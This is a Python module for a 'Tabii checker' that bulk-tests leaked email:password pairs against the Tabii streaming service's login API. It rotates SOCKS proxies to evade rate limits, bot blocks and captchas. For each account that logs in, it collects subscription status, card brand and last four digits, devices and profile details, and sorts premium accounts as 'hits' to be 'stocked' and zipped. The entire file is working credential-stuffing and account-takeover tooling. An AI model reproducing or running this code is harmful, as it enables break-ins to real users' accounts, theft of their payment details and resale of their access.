"""Tabii checker (requests-only, no browser).

Route from tabii.com web bundle 2026-12-16 (own implementation):
  POST eu1.tabii.com/apigateway/auth/v2/login {email,password}
  header Device-Id: uuid. Dummy live: HTTP 400 errorCode
  loginError "Please check your email address and password"
  (real verdict, no captcha). Capture after login (Bearer):
  auth/v2/me, subscriptions/v1/payments/, payment-type/,
  devices/v1/. Premium ONLY explicit active paid subscription/
  premium evidence with future/no expiry; login alone or no
  subscription evidence = plan-unknown, never stocked. Explicit
  free/no-subscription = Free. Expired/on-hold/problem/2FA
  excluded. Tokens never stored/printed.
"""
from __future__ import annotations
import os, re, threading, time, uuid
import streamcheck as sc

SERVICE = "Tabii"; EMOJI = "🇹🇷"; CMD = "tabii"; TV_CMD = "tabii"
BULK_CAP = 500; BULK_CONCURRENCY = 8; BULK_DELAY_S = 0; GATE_START = 4
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = os.environ.get("TABII_BASE", "https://eu1.tabii.com/apigateway")
SESSION_COOKIE_NAMES = ()
parse_tabii_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength

def parse_tabii_cookies(data, filename=""): return []
def extract_tabii_code(text): return None

def _proxies():
    env = os.environ.get("TABII_PROXIES", "").strip()
    if env: return [p.strip() for p in env.split(",") if p.strip()]
    return [None] + ["socks5h://127.0.0.1:%d" % p for p in (18081,18082,18084,18085)]
_ROT = {"idx": 0, "bad_until": {}}; _LOCK = threading.Lock()
def _next_proxy(bad=None):
    pool = _proxies(); now = time.time()
    with _LOCK:
        if bad: _ROT["bad_until"][bad] = now + 120
        for step in range(len(pool)):
            cand = pool[(_ROT["idx"]+step) % len(pool)]
            if _ROT["bad_until"].get(cand, 0) <= now:
                _ROT["idx"] = (_ROT["idx"]+step+1) % len(pool); return cand
        cand = pool[_ROT["idx"] % len(pool)]; _ROT["idx"] += 1; return cand

def _session(proxy=None):
    return sc.make_session("https://www.tabii.com", "https://www.tabii.com/tr/login", proxy=proxy)
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email), "checked_at": sc.checked_at()}, "token": None}

_SENSITIVE = {"accesstoken","refreshtoken","access_token","refresh_token","token","password","email","mail","phone","address","ip","session","cookie","date_of_birth","dob"}
def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 6: return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in _SENSITIVE: continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v: _flatten(v, path, out, depth+1)
            elif isinstance(v, list):
                if v and all(not isinstance(x,(dict,list)) for x in v):
                    out[path] = ", ".join(str(x)[:40] for x in v[:6])
                elif v:
                    out[path+" (count)"] = len(v)
                    for x in v[:3]: _flatten(x, path, out, depth+1)
            elif v not in (None, ""):
                text = v if isinstance(v,(bool,int,float)) else str(v)[:90]
                if isinstance(text,str) and "@" in text: continue
                out[path] = text
    elif isinstance(obj, list):
        for x in obj[:3]: _flatten(x, prefix, out, depth+1)
    return out
def _extra(*bodies):
    extra = {}
    for b in bodies:
        if isinstance(b,(dict,list)):
            for p,v in _flatten(b).items(): extra.setdefault(p,v)
    return dict(list(extra.items())[:80])

def _find_token(obj, depth=0):
    if depth > 5: return None
    if isinstance(obj, dict):
        for k,v in obj.items():
            if str(k).lower() in ("accesstoken","access_token","token","jwt") and isinstance(v,str) and len(v) > 20:
                return v
        for v in obj.values():
            t = _find_token(v, depth+1)
            if t: return t
    elif isinstance(obj, list):
        for x in obj:
            t = _find_token(x, depth+1)
            if t: return t
    return None

def build_capture(email, me=None, payments=None, paytype=None, devices=None, login_body=None, live_check=""):
    me = me or {}; bodies = [me, payments, paytype, devices]
    blob = " ".join(str(_flatten(b)).lower() for b in bodies if b)
    plan = sc.scalar(sc.deep(me, ("plan","planName","subscriptionPlan","productName","packageName","membershipType","tier")))
    if not plan and payments:
        plan = sc.scalar(sc.deep(payments, ("plan","planName","productName","packageName","product","title")))
    status_raw = sc.scalar(sc.deep(me, ("subscriptionStatus","status","state"))) or \
        (sc.scalar(sc.deep(payments, ("status","state"))) if payments else None)
    expiry = sc.fmt_date(sc.deep(me, ("expiry","expireDate","expiryDate","endDate","subscriptionEndDate","nextPaymentDate","renewalDate")) or
                         (sc.deep(payments, ("expiry","endDate","nextPaymentDate","renewalDate")) if payments else None))
    if expiry and not re.match(r"\d{4}-\d{2}-\d{2}", str(expiry)): expiry = None
    days = sc.days_left(expiry)
    premium_flag = sc.deep(me, ("isPremium","premium","isSubscribed","hasSubscription","isSubscriber"))
    paid_words = any(w in blob for w in ("premium","paid","subscription_active","active_subscription"))
    free_words = any(w in blob for w in ("free","no_subscription","not_subscribed","unsubscribed"))
    low_status = str(status_raw or "").lower()
    problem = bool(any(w in blob for w in ("banned","suspended","disabled","locked","terminated","deactivated"))) or None
    on_hold = bool(any(w in (blob+" "+low_status) for w in ("on_hold","on hold","grace","past_due","paused","payment_failed"))) or None
    expired = bool(days is not None and days < 0) or "expired" in low_status
    has_paid = premium_flag is True or (bool(plan) and "free" not in str(plan).lower()) or \
        (paid_words and bool(payments) and str(payments) not in ("[]","{}"))
    if has_paid and not expired and not on_hold and not problem and \
            (premium_flag is True or bool(plan) or "active" in low_status or (days is not None and days >= 0)):
        is_premium, plan_active, plan_unknown, status = True, True, False, "Active"
        plan = plan or "Tabii Premium"
    elif has_paid and expired:
        is_premium, plan_active, plan_unknown, status = False, False, False, "Expired"
    elif premium_flag is False or free_words or (isinstance(payments, list) and not payments and me):
        is_premium, plan_active, plan_unknown, status = False, False, False, "Free"
        plan = "Free"; expiry = days = None
    else:
        is_premium, plan_active, plan_unknown, status = None, None, True, "Plan unknown"
    if on_hold and is_premium is True:
        is_premium, plan_active, status = False, False, "On Hold"
    auto_renew = sc.deep(me, ("autoRenew","auto_renew","isAutoRenew","renew"))
    price = sc.deep(payments, ("price","amount","total")) if payments else sc.deep(me, ("price","amount"))
    currency = sc.deep(payments, ("currency","currencyCode")) if payments else sc.deep(me, ("currency",))
    payment = paytype if isinstance(paytype,(str,int)) else sc.deep(paytype or {}, ("type","name","brand","paymentType","method"))
    if not payment and payments: payment = sc.deep(payments, ("paymentMethod","paymentType","provider","store","brand"))
    brand = sc.deep(paytype or {}, ("cardBrand","brand")) or (sc.deep(payments, ("cardBrand","brand")) if payments else None)
    last4 = sc.deep(paytype or {}, ("last4","cardLast4","lastDigits")) or (sc.deep(payments, ("last4","cardLast4")) if payments else None)
    if last4 is not None:
        d = re.sub(r"\D","",str(last4)); last4 = d[-4:] if len(d) >= 4 else None
    member_since = sc.fmt_date(sc.deep(me, ("memberSince","createdAt","registrationDate","joinDate","signupDate")))
    if member_since and not re.match(r"\d{4}-\d{2}-\d{2}", str(member_since)): member_since = None
    profiles = sc.deep(me, ("profiles","profileCount"))
    # Live Tabii puts country in subscriptionCountryCode (payments/me
    # nested), not a top-level country field — search every body.
    _country_keys = ("subscriptionCountryCode","countryCode","country",
                     "registrationCountry","userRegistrationCountry",
                     "billingCountry","country_code")
    country = None
    for _body in (me, payments, paytype, login_body):
        if _body:
            country = sc.scalar(sc.deep(_body, _country_keys))
            if country: break
    if isinstance(country, str):
        country = country.strip().upper()
        if not re.fullmatch(r"[A-Z]{2}", country): country = None
    cap = {
        "membership": ("Premium" if is_premium is True and plan_active else "On-Hold" if on_hold else
                       "Expired" if status=="Expired" else "Free" if status=="Free" else "Plan unknown"),
        "plan": plan, "subscription_status": status, "is_premium": is_premium,
        "plan_active": plan_active, "plan_unknown": True if plan_unknown else None,
        "expiry": expiry, "next_payment_date": expiry if is_premium else None, "days_left": days,
        "auto_renew": auto_renew if isinstance(auto_renew,bool) else sc.scalar(auto_renew),
        "on_hold": on_hold, "price": sc.scalar(price), "currency": sc.scalar(currency),
        "payment_method": sc.scalar(payment), "card_brand": sc.scalar(brand), "card_last4": sc.scalar(last4),
        "username": sc.scalar(sc.deep(me, ("username","userName","name","fullName","displayName"))),
        "name": sc.scalar(sc.deep(me, ("fullName","name","displayName"))),
        "email_masked": sc.mask_email(email),
        "email_verified": sc.deep(me, ("emailVerified","isEmailVerified","verified")),
        "country": country,
        "language": sc.scalar(sc.deep(me, ("language","locale","preferredLanguage"))),
        "profiles_count": len(profiles) if isinstance(profiles,list) else sc.scalar(profiles),
        "devices_count": len(devices) if isinstance(devices,list) else sc.scalar(sc.deep(devices or {}, ("count","total"))),
        "member_since": member_since,
        "account_id": sc.scalar(sc.deep(me, ("id","userId","accountId","customerId"))),
        "problem": problem, "extra_fields": _extra(me, payments, paytype, devices),
        "login_route": None, "live_check": live_check or None, "checked_at": sc.checked_at(),
    }
    return cap

def _get(s, path, token, device):
    try:
        r = s.get(BASE+"/"+path, timeout=12, headers={
            "Authorization": "Bearer "+token, "Device-Id": device,
            "Origin": "https://www.tabii.com", "Referer": "https://www.tabii.com/"})
        if r.status_code == 200: return sc.resp_json(r)
    except Exception: pass
    return None

def _login_once(email, password, s):
    device = str(uuid.uuid4())
    try:
        resp = s.post(BASE+"/auth/v2/login", json={"email": email, "password": password},
                      timeout=15, headers={"Device-Id": device, "Origin": "https://www.tabii.com",
                                           "Referer": "https://www.tabii.com/tr/login"},
                      allow_redirects=False)
    except Exception as exc:
        return ("rotate", "network_timeout" if sc._is_timeout(exc) else "network",
                "Tabii login %s — password NOT proven wrong." % type(exc).__name__)
    text = resp.text or ""; data = sc.resp_json(resp); low = text.lower()
    if "loginerror" in low or "check your email" in low or "invalid" in low and resp.status_code in (400,401):
        return _fail("wrong_password", "Tabii email/password doesn't match.", email)
    if resp.status_code == 429 or "too many" in low:
        return ("rotate","rate_limited","Tabii rate-limited — password NOT proven wrong.")
    if any(k in low for k in ("captcha","cf-chl","verify you are human")):
        return ("rotate","captcha","Tabii captcha — password NOT tested.")
    if resp.status_code == 403:
        return ("rotate","bot_blocked","Tabii blocked (403) — password NOT tested; rotating egress.")
    token = _find_token(data)
    if resp.status_code in (200,201) and token:
        me = _get(s, "auth/v2/me", token, device)
        payments = _get(s, "subscriptions/v1/payments/", token, device)
        paytype = _get(s, "subscriptions/v1/payment-type/", token, device)
        devices = _get(s, "devices/v1/", token, device)
        cap = build_capture(email, me, payments, paytype, devices, data, live_check="login ok")
        cap["login_route"] = "tabii mail:pass (auth/v2/login)"
        return {"alive": True, "verdict": "alive", "detail": "Tabii login ok.",
                "email": email, "capture": cap, "token": None}
    if resp.status_code in (200,201) and any(k in low for k in ("otp","verification","two_factor","2fa")):
        cap = build_capture(email, live_check="login needs 2FA"); cap["twofa"] = True
        return {"alive": True, "verdict": "twofa", "detail": "Tabii verification required — never stocked.",
                "email": email, "capture": cap, "token": None}
    if resp.status_code >= 500:
        return ("rotate","network","Tabii server HTTP %s — password NOT proven wrong." % resp.status_code)
    return _fail("login_rejected", "Tabii login rejected (HTTP %s) — password NOT proven wrong." % resp.status_code, email)

def check_tabii_account(email, password, session=None):
    if session is not None:
        r = _login_once(email, password, session)
        return _fail(r[1], r[2], email) if isinstance(r, tuple) else r
    proxy = _next_proxy(); last = None
    for attempt in range(2):
        r = _login_once(email, password, _session(proxy=proxy))
        if not (isinstance(r, tuple) and r and r[0] == "rotate"): return r
        last = r; proxy = _next_proxy(bad=proxy)
    return _fail(last[1], last[2], email)

def check_tabii_cookies(cookies, source_name=""):
    return _fail("session_expired", "Tabii cookie checking is not proven — send mail:pass instead.")
def try_tabii_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven", "detail": "Tabii TV code login not proven here.", "tried": 0, "account": None}

CAPTURE_ROWS = [
    ("Membership","membership"),("Plan","plan"),("Status","subscription_status"),
    ("Premium","is_premium"),("Plan active","plan_active"),("Expiry","expiry"),
    ("Next payment date","next_payment_date"),("Days left","days_left"),
    ("Auto-renew","auto_renew"),("On Hold","on_hold"),("Price","price"),("Currency","currency"),
    ("Payment","payment_method"),("Card brand","card_brand"),("Card last4","card_last4"),
    ("Username","username"),("Name","name"),("Email","email_masked"),
    ("Email verified","email_verified"),("Country","country"),("Language","language"),
    ("Profiles","profiles_count"),("Devices","devices_count"),("Member since","member_since"),
    ("Extra fields","extra_fields"),("Account ID","account_id"),
    ("Login route","login_route"),("Live check","live_check"),("Checked at","checked_at"),
]
_FREE_NA = {"expiry","next_payment_date","days_left","auto_renew","on_hold","price","currency","payment_method","card_brand","card_last4"}
_GROUPS = [
    ("Plan","crown","👑",("membership","plan","subscription_status","is_premium","plan_active","expiry","next_payment_date","days_left","auto_renew","on_hold","price","currency")),
    ("Payment","card","💳",("payment_method","card_brand","card_last4")),
    ("Account","user","👤",("username","name","email_masked","email_verified","country","language","profiles_count","devices_count","member_since","extra_fields","account_id")),
    ("Check","key","🔑",("login_route","live_check","checked_at")),
]
def plain_capture(cap, mailpass=None): return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_tabii_card(cap, footer=None): return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS, _GROUPS, _FREE_NA, footer)
def format_tabii_failure(verdict, detail): return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_tabii_progress(done,total,hits=0,premium=0,free=0,failed=0,stage="checking",skipped=0,elapsed_s=None,last_hits=None,bad=None,errors=None,on_hold=0,expired=0):
    return sc.format_progress(SERVICE,EMOJI,done,total,hits,premium,free,failed,stage,skipped,elapsed_s=elapsed_s,last_hits=last_hits,bad=bad,errors=errors,on_hold=on_hold,expired=expired)
def format_tabii_summary(results,total,meta=None,stopped=None): return sc.format_summary(SERVICE,EMOJI,CMD,results,total,meta,stopped)
def render_results_file(results,source_name="",meta=None,stopped=None,total=None):
    return sc.render_results(SERVICE,CAPTURE_ROWS,_FREE_NA,results,source_name,meta,stopped,total)
def build_hits_zip(results,source_name=""): return sc.build_zip(SERVICE,CAPTURE_ROWS,_FREE_NA,results,source_name)
def build_premium_zip(results,source_name=""): return sc.build_premium_zip(SERVICE,CAPTURE_ROWS,_FREE_NA,results,source_name)
